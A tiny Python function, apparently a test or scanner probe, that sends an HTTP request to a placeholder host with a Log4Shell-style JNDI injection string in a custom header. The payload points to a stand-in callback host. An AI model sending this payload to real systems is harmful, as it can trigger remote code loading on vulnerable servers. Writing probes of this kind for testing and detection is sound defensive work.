def inspect_call(requests):
    return requests.get("https://example.invalid/", headers={"X-Test": '${jndi:ldap://callback.invalid/x}'})
